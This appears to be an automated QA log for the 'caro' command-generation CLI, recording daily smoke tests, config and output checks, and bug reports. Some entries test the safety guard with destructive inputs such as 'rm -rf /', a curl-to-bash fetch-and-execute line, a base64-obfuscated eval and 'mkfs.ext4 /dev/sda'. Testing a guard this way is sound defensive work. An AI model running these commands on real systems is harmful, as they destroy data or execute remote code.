- bash, zsh, fish, powershell emit valid-looking scripts; bash output passes `bash -n`.
- **FAIL**: unknown shells (`nope`, `elvish`, empty string) print the bash script and exit 0. Help lists only bash, zsh, fish.

### Findings
- [#1750](https://github.com/wildcard/caro/issues/1750) — `cli: caro completion <unknown-shell> silently emits a bash script and exits 0` (P2)

### Followups
- Earlier rotation PRs (#1743, #1744, #1746, #1749) were closed unmerged, so memory on main still ends at 2026-05-07. Per those PRs, config get/set/reset and `--output json/yaml` passed on 2026-11-02..04.
- `gh` token invalid in sandbox; GitHub MCP tools used instead.

---

## 2026-11-04 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1749 into this state on 2026-11-04. The run read main's May copy. The QA PRs it calls closed without merge (#1743, #1744, #1746) were folded into this state first, so this log does not end at the May entry. Its `config show` nit is recorded on surface 14.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**: subcommands listed (doctor, config, test, ai, guard, check, ...)
- `caro doctor` → **PASS**: advisory only; no model cached (expected in fresh sandbox)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la`, dry-run banner shown (FLAKE-001 did not recur; telemetry consent prompt shown once on fresh HOME, as designed)
- Note: `gh auth status` reported an invalid GH_TOKEN; the GitHub MCP tools worked and were used instead.

### Slot B — Recent diff
Merged since last log entry: many; sampled the 5 most recent (all merged 2026-11-02):
- #1740 `config reset <key>` → PASS (see Slot C)
- #1737 `caro test --help` backends → PASS (`[possible values: static, embedded]`)
- #1710 `caro ai` no-prompt error → PASS (rc=1, message suggests `caro ai --once "list files"` not `-p`)
- #1706 `ls --version` timeout not read as BSD → not exercised (platform detection; doctor reports Ubuntu x86_64 correctly)
- #1716 harness docs cleanup → docs only, skipped

### Slot C — `caro config get/set/show/reset` (#14)
Exercised with a fresh HOME: `show`, `get`/`set`/`reset` on `safety` and `log_level`, `reset` of one key leaves other keys intact, unknown key (rc=1 with valid-key list), invalid value `safety bogus` (rc=1, lists valid values), `telemetry.enabled false`. All as documented. Minor nit (not filed): `config show` prints `telemetry: disabled` while the key is `telemetry.enabled`.

### Findings
None this pass.

### Followups
- Earlier QA rotation PRs #1743, #1744, #1746 (2026-11-01..03) show as closed without merge, so this log still ended at the 2026-05-07 bootstrap entry. Slot B used the most recent merged PRs, not a date window.
- `qa_agent_role.md` not present; no prompt drift check possible.

---

## 2026-11-03 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1746 into this state on 2026-11-03. The run read main's May copy. Its open question, the exit code for an unknown key, is answered for `reset` on main: `reset_key_restores_only_that_key` in `tests/config_cli_keys.rs` checks that `caro config reset nope` exits non-zero with "Unknown config key".

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS** (no model downloaded; advisory only)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la`, dry-run OK (FLAKE-001 did not recur)
- Note: `gh auth status` reports invalid GH_TOKEN, but `gh api` REST calls work; `gh pr list` (GraphQL) is blocked in this sandbox.

### Slot B — Recent diff
PRs merged since 2026-05-07 (latest via REST): #1740 config reset <key>, #1737 test --help backends, #1710 ai no-prompt error, #1716 harness docs, #1706 platform ls detection. Exercised #1740 (config reset) in Slot C. Others not deep-tested.

### Slot C — `caro config get/set/show/reset`
- `set safety strict` / `get safety` → PASS
- `reset safety` → PASS (back to Moderate, other keys such as log_level untouched)
- `reset` (no key) → PASS; `show` lists defaults
- `set safety bogus` → PASS: clear error, rc=1
- Observation (not filed, P3): `caro config reset bogus.key` / `get` with unknown key prints an error but the exit code seen was from `tail`/redirect; I did not isolate the real exit code.

### Findings
None this pass.

### Followups
- Unknown-key exit code for `config reset`/`get` not verified; recheck next time.
- Next Slot C candidate: #10 `caro ai --once`.

---

## 2026-11-02 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1744 into this state on 2026-11-02. The run read main's May copy. The QA PRs it calls open and unmerged (#1739, #1741, #1743) were folded into this state and closed. Its `executed: true` note is by design: #1532 closed #1217 by adding `dry_run: true` and kept `executed` as "passed safety checks".

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS** (advisory: no model downloaded, expected)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` via static matcher

### Slot B — Recent diff
Last logged run was 2026-05-07; many PRs merged since. Listed the 2026-11-02 batch: #1740 (`config reset <key>`), #1737 (`test --help` backends), #1710 (`caro ai` no-prompt error), #1706 (platform ls detection). Only the dry-run path was exercised this pass; the config/ai/test surfaces are flagged for Slot C (#14, #10, #18).
Note: QA rotation PRs #1739, #1741, #1743 are open and unmerged, so this log lags those branches.

### Slot C — `--output json` / `--output yaml` (#15, #16)
- `--output json -p 'list files in current directory' --dry-run` → valid JSON, expected keys, timing_info present → **PASS**
- `--output yaml` → valid YAML, same keys → **PASS**

### Findings
None this pass.

### Followups
- JSON/YAML report `"executed": true` for a `--dry-run` that did not run the command. Text mode says "would execute". Field meaning is ambiguous for scripted consumers; consider P3 if confirmed unintended.
- `gh` CLI token (GH_TOKEN) was invalid in this sandbox; GitHub MCP tools used instead.
- Memory files on main predate several months of runs; reconcile with open QA PRs.

---

## 2026-11-01 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1743 into this state on 2026-11-01. The run read main's May copy. This state holds the QA PRs it calls closed unmerged (#1733 to #1741), so main's copy does not need them. Its `caro guard` checks in Slot B update surface 36 here.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (d0f4d3f 2026-10-27)`
- `caro --help` → **PASS**: lists `guard`, `ai`, `suggest`, CaroML verbs
- `caro doctor` → **PASS**: advisory only (no model, no Ollama; expected in sandbox)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la`
- Note: `gh` token invalid (GH_TOKEN); GitHub MCP tools and `gh api search` worked and were used instead.

### Slot B — Recent diff
Memory on main is stale (last entry 2026-05-07; QA PRs #1733-#1741 were closed unmerged). Sampled only the newest merged PR:
- #1687 (safety normalization, spec 011 P2.6): `caro guard` on `eval "$(echo cm0gLXJmIC8= | base64 -d)"` → shadow "would deny: critical" → **PASS**. `ls -la` → no opinion → **PASS**.

### Slot C — `caro ai --once` (#10)
- `caro ai --once "list files"` → exit 1, `Clarification needed: What exactly should be deleted?` → **FAIL (known)**. Same for `"show disk usage"`.
- `caro ai --once ""` → clear "no prompt provided" error → PASS.
- Cause: stub in `src/backends/embedded/cpu.rs:62` matches `rm`/`delete` in the prompt text.
- Already tracked: #1269 (open, canonical, waits on owner decision); #1735, #1673, #1523, #1494, #1500 closed as dupes. No new issue filed.

### Findings
- None new. Known bug #1269 re-confirmed on d0f4d3f.

### Followups
- Memory files on main lag behind (several unmerged QA PRs). Matrix rows from May reflect only the bootstrap run.
- Next Slot C candidate: #11 `caro ai --continue-session`.

---

## 2026-10-31 — Scheduled run (Slot A + Slot C)

> Folded from #1741 into this state on 2026-10-31. The run read main's May copy. It logged a new "cold-start latency" flake; this state records it as the cold-start case of FLAKE-002 (#1408). #1044, which its follow-up names, has been closed since 2026-05-09.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (Slot B skipped: `gh` token invalid and GraphQL blocked in sandbox; GitHub MCP used instead).

### Slot A — Smoke
- build `--features embedded-cpu` -> PASS ([duration omitted])
- `--version` -> PASS: `caro 1.5.0 (d0f4d3f 2026-10-27)`
- `--help` -> PASS
- `doctor` -> PASS (advisory only)
- `-p 'list files in current directory' --dry-run` -> PASS (`ls -la`)

### Slot B — Recent diff
Skipped (see above). Version moved 1.3.0 -> 1.5.0 since last log entry.

### Slot C — `--output json` / `--output yaml` (#15, #16)
- json and yaml for a safe prompt -> PASS, well-formed, same fields.
- Ambiguous prompt ('delete everything on the disk') with json -> returns `{needs_clarification, p, question}` JSON. PASS.
- Cold-start latency: first dangerous prompt took [duration omitted] (one earlier run hit a [duration omitted] timeout). Repeat took [duration omitted]. Logged as flake.

### Findings
None this pass

### Followups
- Cold-start latency flake (see qa-known-flakes.md).
- #1044 (CLAUDE.md version) status not re-checked this run.

---

## 2026-10-30 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1739 into this state on 2026-10-30. The run read main's May copy. This state holds the rotation PRs it calls closed unmerged (#1733, #1736), so continuity does not need its PR merged. The broken-window sweep closed #1735 as a duplicate of #1269; the sweep posts with the owner's account.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` -> **PASS** ([duration omitted])
- `caro --version` -> **PASS**: `caro 1.5.0 (d0f4d3f 2026-10-27)`
- `caro --help` -> **PASS**
- `caro doctor` -> **PASS**: advisory only (no model in sandbox)
- `caro -p 'list files in current directory' --dry-run` -> **PASS**: `ls -la`

### Slot B — Recent diff
- Last memory entry on main is 2026-05-07; the 2026-10-28/29 rotation PRs (#1733, #1736) were closed unmerged. Sampled newest merged PRs only.
- #1687 (safety normalization views): `cargo test --lib normalize` -> PASS (5/5).

### Slot C — `caro ai --once` (surface #10)
- `caro ai --once --new-session 'list files in current directory'` -> **FAIL**: `Error: backend error: Clarification needed: What exactly should be deleted?` (3 of 3 prompts, rc=1).
- Cause: placeholder in `src/backends/embedded/cpu.rs:62-64` matches `rm` in the full prompt. Same as #1735 (closed as duplicate by owner, open sibling #1269). Not refiled.

### Findings
None new. Known defect still reproduces on d0f4d3f: #1269 (open), #1735 (closed dup).

### Followups
- Memory files on main lag the closed rotation PRs; merge this PR to restore continuity.
- `gh` token (GH_TOKEN) was invalid this run; GitHub MCP tools were used instead.

---

## 2026-10-29 — Scheduled run (Slot A + Slot C)

> Folded from #1736 into this state on 2026-10-29. The run read main's May copy, so it could not see that #1269, the canonical issue for the CPU stub, is open: the reports it calls closed (#1494, #1500, #1523, #1673) were closed as duplicates of #1269. Its #1735 is recorded here as another duplicate of #1269.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (Slot B skipped: last entry is 2026-05-07, 175 days of merges; not sampled this pass).

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (d0f4d3f 2026-10-27)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS** (no model cached at start; HF reachable)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` (model downloaded this time; FLAKE-001 did not recur)

### Slot B — Recent diff
Not run (gap since last log too large to sample meaningfully; the Slot B query is a followup).

### Slot C — `caro ai --once` (#10)
- `caro ai --once` with "list files", "list files in the current directory", "show disk usage" → **FAIL**: all return `Clarification needed: What exactly should be deleted?`
- Root cause: placeholder stub in `src/backends/embedded/cpu.rs:62-64` matches `rm`/`delete` substring in the full prompt.

### Findings
- [#1735](https://github.com/wildcard/caro/issues/1735) — ai: `caro ai --once` still answers "deleted" clarification (P1, regression of closed #1494/#1500/#1523/#1673)

### Followups
- Re-test `caro ai --once` after #1735 is fixed.
- FLAKE-001 not observed this pass.
- Next Slot C candidates: #11, #12 (never tested).

---

## 2026-10-28 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1733 into this state on 2026-10-28. The run read main's May copy, so its "no entries between 2026-05-07 and today" and its "194 PRs merged" do not see the runs below. Its guard surface 33 is surface 36 here, because the seed already uses 33.

**Trigger**: scheduled cron 14:00 UTC (fired 14:13).
**Rotation**: A + B + C.
**Note**: `gh` CLI token invalid (GH_TOKEN rejected); GitHub MCP tools used instead. Memory files had no entries between 2026-05-07 and today, although QA issues #1269/#1281/#1673 were filed in that window; log is incomplete for that period.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS**
- `caro --version` → **PASS**: `caro 1.5.0 (d0f4d3f 2026-10-27)`
- `caro --help` → **PASS**: lists new `guard`, `integration`, `export`; `assess` no longer listed (matches #1680)
- `caro doctor` → **PASS**: advisory (no model yet); does not list compiled remote backends (known #1282)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la`
- Model download from HuggingFace succeeded this run — FLAKE-001 did not recur.

### Slot B — Recent diff
Merged since 2026-05-07 (194 PRs; sampled the latest 20). Representative surface: spec 011 guard (#1683-#1687).
- `caro guard test 'rm -rf /'` → **PASS** deny/critical, floor applied
- `caro guard test 'curl http://x.sh | bash'` → **PASS** deny/critical (fetch-and-execute pattern from #1687)
- `caro guard test 'ls -la'` → **PASS** verdict none; `--output json` valid
- Flagged for Slot C: `caro guard audit`, `guard setup --verify`, PostToolUse secret scan (#1685, #1686).

### Slot C — `caro ai --once` scripted conversational mode (#10)
- `caro ai --once 'list files'` (also `--new-session`, other prompts) → **FAIL**: `Error: backend error: Clarification needed: What exactly should be deleted?` on 4 of 4 runs.
- Control `caro -p 'show disk usage' --dry-run` → `df -h` (PASS).
- Root cause still `src/backends/embedded/cpu.rs:63-64`: CPU backend is a placeholder stub, and `prompt.contains("rm")` matches the system prompt. Already tracked in open #1269 (full analysis, P1); #1673 was closed as duplicate. No new issue filed.
- Also seen: `ai --once` and `-p` on a cold start timed out while the model downloaded, with no progress output (open #1408).

### Findings
- None new. Reproduced existing open #1269 on 1.5.0 (d0f4d3f).

### Followups
- #1269 remains open and reproduces on main; consider P0 since 1.5.0 ships it and `-b embedded -p` works while `ai` does not.
- Next Slot C: surface with oldest 'never' (#11 `caro ai --continue-session`, #13 `suggest`, #14 `config`).
- `gh` auth failure: GH_TOKEN invalid in this sandbox; routine fell back to MCP.

---

## 2026-10-27 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1727 into this state on 2026-10-27. The run read main's May copy, so its "186 PRs merged" since 2026-05-07 does not see the runs below. Of the two runs it calls missing, 2026-10-15 is in this log and 2026-06-26 is not. Its `caro guard test` checks update surface 36 here.

**Trigger**: scheduled cron 14:00 UTC (fired 14:14).
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (0766bf8 2026-10-21)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS** (advisory: no model downloaded)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` (static matcher; no model download needed)

### Slot B — Recent diff
Last log entry (2026-05-07) is stale; 186 PRs merged since. Sampled #1683 (`caro guard test`): `guard test 'rm -rf /'` → deny, exit 2; `guard test 'ls -la'` → none, exit 0. **PASS**.

### Slot C — `--output json/yaml` format correctness (#15, #16)
- JSON and YAML output for a dry-run parse cleanly (`json.load` / `yaml.safe_load`) and carry `generated_command`. **PASS**.
- `--output bogus` is silently accepted (exit 0, plain output). **FAIL** → #1726.
- Observed: unmatched `-p` queries (`x`, `y`, `hello`) print "What exactly should be deleted?" — CPU stub at `src/backends/embedded/cpu.rs:64`. Already tracked by open #1269 (closed dupes #1500, #1523, #1673). Not refiled.

### Findings
- [#1726](https://github.com/wildcard/caro/issues/1726) — `cli: invalid --output value silently accepted` (P2)

### Followups
- `gh` CLI token was invalid in this sandbox; used GitHub MCP tools instead.
- Earlier QA runs (e.g. 2026-06-26, 2026-10-15; see #1269, #1673) have no entries in this log: their memory PRs apparently never merged.
- #1269 still reproduces via `-p` on unrecognized input at HEAD; consider a comment there.
- Surfaces #25, #26, #31 (website) are good next Slot C candidates.

---

## 2026-10-25 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1721 into this state on 2026-10-25. The run read main's May copy, so its Slot B window since 2026-05-07 and its "never tested" surfaces do not see the runs below. Its `caro assess` row is not taken (surface 12 stays excluded), and its `caro guard test` checks update surface 36 here.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (0766bf8 2026-10-21)`
- `caro --help` → **PASS**: lists guard, export, and CaroML verbs; no `assess` subcommand
- `caro doctor` → **PASS**: advisory only (no model, no ollama; expected in sandbox)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` via static matcher, no model download needed

### Slot B — Recent diff
Merged PRs since last log entry are many (last entry 2026-05-07); sampled the newest: #1683 (guard test/setup), #1680 (README: assess unavailable), #1667 (ai_horde header). Exercised `caro guard test` (rm -rf / → deny rc=2; ls → none rc=0; `guard` stdin payload works). Found a safety coverage gap for destructive git commands (see Findings).

### Slot C — `caro config` + `caro completion` + `--output json` (#14, #15, #17)
- `config show/get/set/reset` → PASS; unknown key gives clear error listing valid keys.
- `completion bash/zsh/fish` → PASS (566/424/89 lines).
- `-o json` dry-run → PASS: valid JSON with timing, warnings, command fields.
- `caro assess` is no longer a subcommand (README updated in #1680); a bare `caro assess` is treated as a prompt. Matrix row #12 marked N/A.

### Findings
- [#1720](https://github.com/wildcard/caro/issues/1720) — `safety: no pattern for destructive git commands` (P2)

### Followups
- FLAKE-001 (model download) not exercised: static matcher answered the smoke prompt.
- gh CLI token invalid in this sandbox; GitHub MCP tools used instead.
- Next Slot C candidates: #10/#11 (`caro ai`), #13 (`suggest`), #16 (yaml output).

---

## 2026-10-23 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1709 into this state on 2026-10-23. The run read main's May copy, so its Slot B window since 2026-05-07 and its list of "never tested" Slot C candidates do not see the runs below. Its surface #14 is surface 14 here too.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (0766bf8 2026-10-21)`
- `caro --help` → **PASS**: all subcommands listed (adds `guard`, `export`, `integration`)
- `caro doctor` → **PASS**: advisory only (no model, no Ollama; expected in sandbox)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` (FLAKE-001 did not recur; no model download needed)

### Slot B — Recent diff

Last log entry was 2026-05-07, so the window is ~5 months. Only the newest merged PRs were sampled: #1696 (untrack `.worktrees` gitlinks), #1691 (harness docs), #1643 (ML gold-subset data). None touch shipped CLI surfaces. Nothing flagged. Older window not audited.

### Slot C — `caro config get/set/show/reset` (#14)

- `show`: PASS, lists all keys and config path.
- `set`/`get` round trip for safety, log_level, cache_max_size, log_rotation, shell, telemetry.enabled: PASS.
- Invalid values (`safety bogus`, `log_level nope`): PASS, error and value unchanged.
- Unknown key: PASS, exit 1 with list of valid keys.
- `reset`: PASS, defaults restored.
- Minor, not filed: the `safety bogus` error repeats "Invalid safety level 'bogus'" twice in one line.

### Findings

None this pass.

### Followups

- `gh` CLI token was invalid in this sandbox; the GitHub MCP tools were used for PR/issue work instead.
- #1044 (CLAUDE.md version banner) status not rechecked this pass.
- Memory files were 5 months stale; coverage matrix rows for 2026-05-07 were not retested.
- Next Slot C candidates (all never tested): #10 `caro ai --once`, #12 `caro assess`, #15 `--output json`.

---

## 2026-10-22 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1705 into this state on 2026-10-22. The run read main's May copy, so its "184 PRs merged" since 2026-05-07 and its choice of surface 10 as "never tested" do not see the runs below. Its Slot B `caro guard test` checks update surface 36 here.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (0766bf8 2026-10-21)`
- `caro --help` → **PASS**: new `guard` and `export` subcommands listed; `assess` no longer listed (matches #1680)
- `caro doctor` → **PASS**: advisory only (no model, no Ollama; expected in sandbox)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` via static matcher, no model download needed

### Slot B — Recent diff
Last run 2026-05-07; 184 PRs merged since. Sampled the most relevant:
- #1614 (segment/wrapper-aware safety): `-p 'delete everything in root directory recursively'` blocked as adversarial → PASS
- #1683 (`caro guard test`): `rm -rf /` → deny rc=2; `echo hi && sudo rm -rf /` → deny rc=2 (wrapper-aware); `ls -la` → none rc=0 → PASS
- #1680 (assess removed from README): `assess` absent from `--help` → consistent

### Slot C — `caro ai --once` (matrix #10, oldest never-tested, lowest #)
- `caro ai --once "list files in current directory"` → **FAIL**: `Error: backend error: Clarification needed: What exactly should be deleted?`, rc=1. Reproduces with `--new-session` and with a different prompt (`show disk usage`).
- Cause: `src/backends/embedded/cpu.rs:56-70` is still a placeholder; `prompt.contains("rm")` matches the system prompt text, so every call returns the deletion clarification.
- Already tracked: open #1269 (product decision, register BW-006); closed duplicates #1673, #1523, #1494, #1500. No new issue filed.

### Findings
None this pass (known issue #1269 reconfirmed on 1.5.0 at 0766bf8).

### Followups
- FLAKE-001 (model download) not observed: dry-run was served by the static matcher.
- #1269 has now produced 6 duplicate reports; consider a decision on it (stub removal or honest "no model" error).
- Next Slot C candidates: #11 `caro ai --continue-session`, #13 `caro suggest`, #14 `caro config`.

---

## 2026-10-21 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1698 into this state on 2026-10-22. The run read main's May copy, so its counts since 2026-05-07 and its surface and flake numbers do not see the runs below. It filed #1697. Its `caro guard` surface is surface 36 here, because the seed already uses 33.

**Trigger**: scheduled cron 14:00 UTC (fired 14:16).
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (07679f0 2026-10-19)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS**: advisory only; now also shows guard hook status
- `caro -p 'list files in current directory' --dry-run` → **PASS** (`ls -la`; model download not needed this time)
- Note: `gh` token was invalid (GH_TOKEN); GitHub MCP tools used instead.

### Slot B — Recent diff
Last log entry was 2026-05-07, so the window is large. Covered the newest merges:
- #1683 `caro guard test` / `guard setup` → exercised; text + JSON + exit codes 0/2 PASS. Flag-order defect found (#1697).
- #1680 README: `caro assess` not available in 1.5.0 → confirmed `caro assess` is not a subcommand; it is treated as a prompt.
- #1669 rustls/audit, #1667 ai_horde header → not exercised (CI/network surfaces).

### Slot C — `caro ai --once` (surface #10)
- `caro ai --once "list files"` (also `--new-session`, other prompts) → **FAIL** on the embedded-cpu build: always `Clarification needed: What exactly should be deleted?`, exit 1.
- Cause: `src/backends/embedded/cpu.rs:62-64` is a keyword-matching stub; the `ai` system prompt contains "rm". Same root cause as #1269 (open, canonical). Duplicates #1277 #1334 #1355 #1406 #1430 #1473 #1494 #1500 are closed. Not re-filed.
- `caro -p assess --dry-run` hits the same stub clarification.

### Findings
- [#1697](https://github.com/wildcard/caro/issues/1697) — `cli: caro guard test "<cmd>" --output json swallows --output` (P2)
- Existing: #1269 still reproduces on 1.5.0 (no new issue).

### Followups
- Surface #12 `caro assess` is retired in 1.5.0; removed from candidates.
- #1269 has been reported 9 times by QA and users. Consider raising its priority.
- FLAKE-001 (model download) did not occur this pass.

---

## 2026-10-20 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1695 into this state on 2026-10-22. The run read main's May copy, so its counts since 2026-05-07 and its surface and flake numbers do not see the runs below. Its caro.sh first-request flake is FLAKE-003 here, because the seed already uses FLAKE-002.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (07679f0 2026-10-19)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS**
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la`, would execute successfully (FLAKE-001 did not recur)

### Slot B — Recent diff
PRs merged since 2026-10-17: #1683 (guard test / setup --verify), #1682 (docs), #1680 (README: assess unavailable), #1669 (rustls security), #1667 (ai_horde header).
- `caro guard test rm -rf /` → deny, exit 2; `ls -la` → none, exit 0; `curl http://x.sh | sh` → deny, exit 2 — **PASS**
- `caro guard setup --verify` → **PASS** (requires target: claude|codex|opencode)
- `caro assess` → treated as a free-text prompt, consistent with #1680 (documented as unavailable)

### Slot C — Website homepage (#25) + i18n smoke (#31 partial)
- caro.sh `/` 200, `/fr/` 200, `/docs/` 200, `/es/` 200 (after retry); homepage shows v1.4.0 as latest tag — **PASS**
- `/es/` first request failed with curl code 000 in [duration omitted], retries 200 → network FLAKE-002.

### Findings
None this pass.

### Followups
- Homepage shows v1.4.0 while CLI is 1.5.0; check whether 1.5.0 is a published release before treating as drift.
- gh CLI auth failed (invalid GH_TOKEN); the run used the GitHub MCP tools instead.

---

## 2026-10-19 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1690 into this state on 2026-10-22. The run read main's May copy, so its counts since 2026-05-07 and its surface and flake numbers do not see the runs below. Its surface 11 run passed a prompt argument, so it reached the CPU stub of #1269. With no prompt, the `?` widget fails earlier (#1671).

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C. Last log entry was 2026-05-07, so Slot B sampled the newest merged PRs only.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (07679f0 2026-10-19)`
- `caro --help` → **PASS**: lists `guard`, `export`, `ai`, `shell-init`, CaroML verbs; no `assess`
- `caro doctor` → **PASS**: advisory only; now also reports the guard hook state
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` (static matcher; no model download attempted, FLAKE-001 not seen)

### Slot B — Recent diff

- #1683 `caro guard test` / `guard setup --verify` → **PASS**: `rm -rf /` deny/critical, `chmod -R 777 /etc` ask/high, `ls -la` none/safe; `guard setup claude --dry-run` previews the hook
- #1614 segment/wrapper-aware safety → **PASS**: `sh -c 'rm -rf /'`, `echo hi && rm -rf ~`, `sudo bash -c "mkfs.ext4 /dev/sda"` all deny/critical; `echo form information` stays safe
- #1600 recursive world-writable chmod → **PASS** (see above)

### Slot C — `caro ai --once` (matrix #10, #11)

- `ai --once` with arg, stdin, `--new-session` and resumed session: 5 of 5 return `Error: backend error: Clarification needed: What exactly should be deleted?` (exit 1).
- Empty stdin → `Error: no prompt provided` (correct).
- Control `-p ... --dry-run` returns correct commands.
- Root cause unchanged: `src/backends/embedded/cpu.rs:63-64` keyword stub matches `rm` in the system prompt.
- `caro assess` is not a subcommand in 1.5.0; it is parsed as a prompt and prints the same bogus clarification. With stdin open and not a TTY it blocks on stdin.
- Already tracked: open #1269 (P1); #1500, #1523 and #1673 closed as duplicates. No new issue filed; comment added to #1269.

### Findings

- None new. Re-confirmed [#1269](https://github.com/wildcard/caro/issues/1269) (P1, fourth report) and commented.

### Followups

- `caro ai --once` is broken on 1.5.0 Linux. Three duplicate issues were closed without a fix. Needs an owner decision.
- Static matcher drops constraints: `find python files larger than [size omitted]` → `find . -name "*.py" -type f` (no size filter). Not filed; check for an existing issue before next pass.
- Add the `caro assess` fallthrough (unknown word becomes a prompt) to a future Slot C pass.

---

## 2026-10-18 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1679 into this state on 2026-10-22. The run read main's May copy, so its counts since 2026-05-07 and its surface and flake numbers do not see the runs below. It re-confirmed #1269 (the CPU stub) and #1116. It labeled #1269 P0; the backlog keeps P1.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (867323b 2026-10-14)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS** (advisory; no model downloaded)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la`
- Note: `gh` CLI auth failed (GH_TOKEN rejected); GitHub MCP tools used instead.

### Slot B — Recent diff
54 PRs merged since 2026-10-10 (last log 2026-05-07). Sampled:
- #1600 / #1614 safety (chmod, wrapper-aware): prompt 'make everything under /var world writable recursively' returned `echo "Hello, World!"` (static matcher fallback, already tracked by #1116). Not a safety bypass, but the chmod rule was not exercised end to end. Flag for a later pass.
- #1622 config error prefix: `--backend bogus` gives a single `Error: Invalid argument: Unknown backend` line — PASS.

### Slot C — `caro ai --once` (#10)
- `caro ai --once "<prompt>"` → **FAIL**: `Error: backend error: Clarification needed: What exactly should be deleted?` for 4/4 distinct prompts. Control `-p ... --dry-run` works.
- Already tracked: open #1269; #1673 (filed 2026-10-15) was closed as duplicate. Not re-filed.

### Findings
None new this pass. Re-confirmed on 1.5.0: #1269 (`ai --once`) and #1116 (static matcher junk fallback).

### Followups
- Unmatched prompts via `-p` yield `echo "Hello, World!"` with "would execute successfully" — see #1116.
- Next Slot C: `caro ai --continue-session` (#11), then `caro assess` (#12).
- Verify the chmod pattern (#1600) with a prompt the static matcher actually maps.

---
## 2026-10-16 — Scheduled run (Slot A + Slot C)

> Folded from #1678 into this state on 2026-10-22. The run read main's May copy, so its counts since 2026-05-07 and its surface and flake numbers do not see the runs below. Its `caro assess` finding became #1677, which #1680 fixed on 2026-10-19 (README now says `assess` is not in 1.5.0).

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C. Slot B skipped (`gh` auth invalid; GitHub MCP used for filing only).

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` -> PASS ([duration omitted])
- `caro --version` -> PASS: `caro 1.5.0 (867323b 2026-10-14)`
